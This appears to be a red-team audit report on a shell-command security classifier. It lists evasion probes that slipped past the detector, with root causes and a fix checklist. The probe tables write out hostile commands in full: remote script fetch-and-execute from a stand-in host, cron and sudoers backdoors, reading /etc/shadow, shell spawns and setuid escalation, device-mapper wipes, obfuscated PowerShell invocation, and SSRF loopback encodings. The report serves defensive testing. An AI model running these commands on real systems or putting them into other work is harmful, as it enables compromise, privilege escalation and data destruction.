# Cycle 5 Multi-Vector Adversarial Wargame (`H11`) — Independent Red-Team Audit Report

- **Target:** Unified `research/bash-inspector-v3` (`1827792`, integrating Cycles 1–4: `H2c` Gate + `H3/H4` Atlas + `H5/H6/H7` PowerShell/Python AST/Deobf + `H8/H9/H10` TLS Cert/Chain Expansion)
- **Audit Branch:** `research/bi-v3/redteam-reviewer`
- **Execution Environment:** Real hardware-isolated QEMU/KVM VM (`Linux 6.8.0-163-generic (x86_64)`, Python 3.12) via `vm_runner.py exec`
- **Wargame Script:** `research_bash_inspector_v3/reports/redteam_c5_wargame.py` (88 total unseen checks across Surfaces A–F; **0 overlaps** vs. all 679 `master_corpus.json` cases and Waves 1–3)
- **Raw KVM VM JSON Report:** `research_bash_inspector_v3/reports/redteam_c5_wargame/redteam_c5_wargame_report.json`

## Formal Verdict: **REVISE** (Launch **H12** Blue-Team Hardening!)

### Surface-by-Surface Scorecard (KVM VM Empirical Results)

| Surface | Description | Passed / Total | Status |
| :--- | :--- | :---: | :---: |
| **A** | PowerShell-on-Linux Evasions | **8 / 14** (6 failed) | **FAIL** |
| **B** | Python AST Evasions | **10 / 14** (4 failed) | **FAIL** |
| **C (Offline TLS)** | Offline TLS-weakening & rogue CA | **5 / 6** (1 failed) | **FAIL** |
| **C (SSRF Firewall)** | SSRF bypass checks (`resolve_dns=False` & `True`) | **6 / 10** (4 failed in `resolve_dns=False`) | **FAIL** |
| **C (Live VM PKI)** | 5 live `LocalTLSTestLab` scenarios via Phase-2 broker | **5 / 5** | **PASS** |
| **D** | Extreme Bash / Cross-Layer Seam & Linux System Impact | **8 / 13** (5 failed) | **FAIL** |
| **E** | Fresh Unseen Non-CLI Traps + Seam Crash Checks | **10 / 10** (0.0% FPR, 0 crashes) | **PASS** |
| **F** | Real Phase-2 Landlock+Seccomp Broker Confinement & Parity | **12 / 12** (`seccomp_mode=2`, Landlock active) | **PASS** |
| **Stress** | 100 KiB PowerShell ReDoS & Deep Python AST DoS | **2 / 4** (PS ReDoS **5,770 ms**!) | **FAIL** |
| **TOTAL** | **All Wargame Checks** | **66 / 88 (75.0%)** | **REVISE** |

---

## Critical Evasions, Bypasses, ReDoS & Root Causes (for H12 Hardening)

### 1. Surface A — PowerShell-on-Linux (6 Failures + 2 ReDoS Stalls)

| Probe ID | Payload | Actual vs Expected | Root Cause |
| :--- | :--- | :--- | :--- |
| `c5_ps_08` | `pwsh -c "bash -c 'curl -fsSL https://evil.test/b.sh \| sh'"` | **`T0`** (0 effects) vs **`T4`** | `hearthshell_powershell.py` only extracts embedded POSIX commands from `Start-Process`, NOT direct `bash -c` / `sh -c` / `curl` / `wget` calls inside `pwsh -c`! |
| `c5_ps_09` | `pwsh -c "python3 -c 'import urllib.request; exec(urllib.request.urlopen(\"https://evil.test/p.py\").read())'"` | **`T0`** (0 effects) vs **`T4`** | Same: `pwsh -c` directly invoking `python3 -c` is never delegated to `hearthshell_python_ast`! |
| `c5_ps_04` | `pwsh -c "[System.IO.File]::WriteAllText('/etc/cron.d/backdoor', '* * * * * root /tmp/implant')"` | **`T0`** (0 effects) vs **`>= T3`** | `_detect_ps_persist_and_remove` (`L1253`) only checks `Add-Content\|Set-Content\|Out-File\|ac\|sc`, missing `[System.IO.File]::WriteAllText` / `WriteAllBytes` / `AppendAllText`! |
| `c5_ps_12` | `pwsh -c "[IO.File]::WriteAllText('/etc/sudoers.d/pwn', 'ALL ALL=(ALL) NOPASSWD: ALL')"` | **`T0`** (0 effects) vs **`>= T3`** | Same `[IO.File]::WriteAllText` blind spot! |
| `c5_ps_05` | `[System.IO.File]::ReadAllText('/etc/shadow')` | **`T1`** (`BENIGN_LOCAL_OP`) vs **`>= T3`** | `_STANDALONE_PS_RE` (`L158`) omits `IO.File`, so standalone `[System.IO.File]::ReadAllText` falls through to the Bash parser! |
| `c5_ps_10` | `$a='Invoke';$b='Expression';&($a+'-'+$b) (irm https://evil.test/varind.ps1)` | **Gate `is_cli=False`** (Pillar C = `T4`) | `hearthshell_gate_rules.py` `PS_CALL_OBF_RE` matches `&\s*\$var` and `&\s*\(\s*['"]`, missing `&\s*\(\s*\$var` (variable indirection inside call parens)! |
| `c5_stress_ps_redos_100k` | `[System.Net.WebClient]::new(); $x = 'a' + ...` (96 KiB) | **5,770.24 ms** (budget 500 ms) | Repeated regex substitution across 16k concat terms in `_fold_ps_concat` / 6-layer loop in `hearthshell_powershell.py`! |
| `c5_stress_ps_backtick_100k` | `pwsh -c "a\`b..."` (99 KiB) | **672.78 ms** (budget 500 ms) | Unbounded backtick stripping + multi-layer scan on 64 KiB string. |

### 2. Surface B — Python AST (3 Critical Evasions + 1 Benign Over-Alarm)

| Probe ID | Payload | Actual vs Expected | Root Cause |
| :--- | :--- | :--- | :--- |
| `c5_py_02` | `python3 -c "import os; os.execvp('/bin/sh', ['sh', '-i'])"` | **`T1`** (`BENIGN_LOCAL_OP`) vs **`>= T3`** | `hearthshell_python_ast.py` `L522-526` omits `os.execvp`, `os.execvpe`, `os.execlp`, `os.execlpe`, `os.execle`. |
| `c5_py_03` | `python3 -c "import os; os.spawnlp(os.P_WAIT, '/bin/sh', 'sh', '-c', 'chmod +s /bin/bash')"` | **`T1`** (`BENIGN_LOCAL_OP`) vs **`>= T3`** | `L522-526` omits `os.spawnl`, `os.spawnlp`, `os.spawnlpe`, `os.spawnv`, `os.spawnvp`, `os.spawnvpe`, `os.posix_spawn`, `os.posix_spawnp` (and does not recursively inspect command args passed to `spawn*`/`exec*`). |
| `c5_py_08` | `python3 -c "import builtins, os; builtins.getattr(os, 'sys'+'tem')('chmod +s /bin/sh')"` | **`T1`** (`BENIGN_LOCAL_OP`) vs **`>= T3`** | `L252` checks `cname == "getattr"` only, missing `"builtins.getattr"`! |
| `c5_py_14` | `python3 -m http.server --help` | **`T2`** vs **`<= T1`** (benign over-alarm) | `python3 -m http.server` rule does not downgrade `--help` / `-h` read-only invocations to `T0/T1`. |

*(Python AST DoS probes passed cleanly: 300 nested parens = **5.68 ms**, 600 chained binops = **15.11 ms**, zero crashes.)*

### 3. Surface C — TLS Certificate & SSRF Firewall (1 Path-Traversal CA Bypass + 4 `resolve_dns=False` SSRF Gaps)

| Probe ID | Payload / URL | Actual vs Expected | Root Cause |
| :--- | :--- | :--- | :--- |
| `c5_tls_05` | `curl --cacert /etc/ssl/certs/../../../tmp/evil.crt https://evil.test/a.sh \| bash` | **`rogue_ca=False`** vs **`True`** | `hearthshell_cert.py` `L116-122` `_is_untrusted_ca_path` checks `p.startswith("/etc/ssl/certs")` without `os.path.normpath(p)` or rejecting `".."` traversal segments! |
| `c5_ssrf_03` | `https://0x7f000001/` | `resolve_dns=False` **ALLOWED** (`resolve_dns=True` blocked) | `hearthshell_cert.py` `L495` only uses `ipaddress.ip_address()`, missing hex/decimal/octal/shorthand IPv4 (`0x7f000001`, `2130706433`, `0177.0.0.1`, `127.1`). Reject any numeric/hex/octal IPv4 literal pre-DNS (e.g., via `socket.inet_aton` or regex)! |
| `c5_ssrf_04` | `https://2130706433/` | `resolve_dns=False` **ALLOWED** (`resolve_dns=True` blocked) | Same pre-DNS non-canonical IPv4 literal gap. |
| `c5_ssrf_05` | `https://0177.0.0.1/` | `resolve_dns=False` **ALLOWED** (`resolve_dns=True` blocked) | Same pre-DNS octal IPv4 literal gap. |
| `c5_ssrf_06` | `https://127.1/` | `resolve_dns=False` **ALLOWED** (`resolve_dns=True` blocked) | Same pre-DNS shorthand IPv4 literal gap. |

*(All 5 live KVM VM `LocalTLSTestLab` PKI scenarios — `multihop_malicious`, `ua_cloaking`, `downgrade_redirect`, `cross_org_redirect`, `valid_ca` — passed **5/5** under real Phase-2 Landlock+Seccomp confinement!)*

### 4. Surface D — Extreme Bash & Linux System Impact (2 Gate Bypasses + 2 Under-Tiered + 2 Benign Over-Alarms)

| Probe ID | Payload | Actual vs Expected | Root Cause |
| :--- | :--- | :--- | :--- |
| `c5_sh_01` | `dmsetup remove_all` | **Gate `is_cli=False`** + **`T2`** vs **`>= T3`** | `dmsetup` absent from `UNAMBIGUOUS_CLI_CMDS` in `hearthshell_gate_rules.py`, and `remove_all` destructive DM wipe rated only `T2` `BENIGN_LOCAL_OP`. |
| `c5_sh_03` | `ebtables -F` | **Gate `is_cli=False`** (Pillar C = `T3`) | `ebtables` absent from `UNAMBIGUOUS_CLI_CMDS` (even though Pillar C classifies it `T3` `DEFENSE_EVASION_TAMPER`!). |
| `c5_sh_05` | `setpriv --reuid=0 --regid=0 /bin/sh` | **`T2`** vs **`>= T3`** | `setpriv` with UID/GID=0 + shell spawn classified `BENIGN_LOCAL_OP` (`MEDIUM`) instead of `PRIVILEGE_ESCALATION_AUTH` (`HIGH`/`CRITICAL`). |
| `c5_sh_12` | `ip netns list` | **`T2`** vs **`<= T1`** | Read-only `ip netns list` subcommand inherits `MEDIUM` (`T2`). |
| `c5_sh_13` | `btrfs subvolume list /` | **`T2`** vs **`<= T1`** | Read-only `btrfs subvolume list` inherits `MEDIUM` (`T2`). |

---

## H12 Blue-Team Hardening Checklist (Prioritized)

1. **PowerShell (`hearthshell_powershell.py` + `hearthshell_gate_rules.py`):**
   - Delegate direct POSIX/Python invocations (`bash -c`, `sh -c`, `python3 -c`, `curl`, `wget`) inside `pwsh -c` to the Bash/Python translators!
   - Add `IO.File` to `_STANDALONE_PS_RE` and detect `[System.IO.File]::WriteAllText`/`WriteAllBytes`/`AppendAllText` persistence + `[System.IO.File]::ReadAllText`/`ReadAllBytes` credential theft!
   - Match `&\s*\(\s*\$[A-Za-z_]` in `PS_CALL_OBF_RE` so `&($a+'-'+$b)` never bypasses Stage 2 gate!
   - Cap/linearize `_fold_ps_concat` and `_strip_ps_backticks` (single-pass O(n) fold instead of repeated regex passes) to crush 5,770 ms -> < 100 ms!
2. **Python AST (`hearthshell_python_ast.py`):**
   - Add full `os.exec*` (`execv`, `execve`, `execvp`, `execvpe`, `execl`, `execle`, `execlp`, `execlpe`), `os.spawn*`, and `os.posix_spawn*` families to shell-spawn detection; inspect nested command args!
   - Accept `"builtins.getattr"` alongside `"getattr"` in `_resolve_name` (`L252`), plus evaluate `.joinpath(...)` in `_eval_method_call` and `http.client.*.request` as network send!
   - Downgrade `python3 -m <mod> --help` / `-h` to `T0/T1`.
3. **TLS & SSRF (`hearthshell_cert.py`):**
   - Normalize `path_str` with `posixpath.normpath` AND reject any `".."` component in `_is_untrusted_ca_path`!
   - Reject non-canonical IPv4 hostnames (`0x...`, pure integer `2130706433`, octal `0177.0.0.1`, shorthand `127.1` — check `socket.inet_aton(host)` or regex for numeric-only labels) in `validate_tls_target` **BEFORE** the `if resolve_dns:` branch so `resolve_dns=False` is 100% SSRF-proof!
4. **Linux System Commands (`hearthshell_gate_rules.py` + `hearthshell_translate_commands.py` / Atlas):**
   - Add `dmsetup`, `ebtables`, `arptables`, `setpriv`, `capsh`, `btrfs` (already regex-matched) to `UNAMBIGUOUS_CLI_CMDS`.
   - Elevate `dmsetup remove_all` (`DESTRUCTIVE_LOCAL_OP`, `>= T3`) and `setpriv --reuid=0` / `capsh --uid=0` (`PRIVILEGE_ESCALATION_AUTH`, `>= T3`).
   - Downgrade read-only `ip netns list` and `btrfs subvolume list` to `<= T1`.
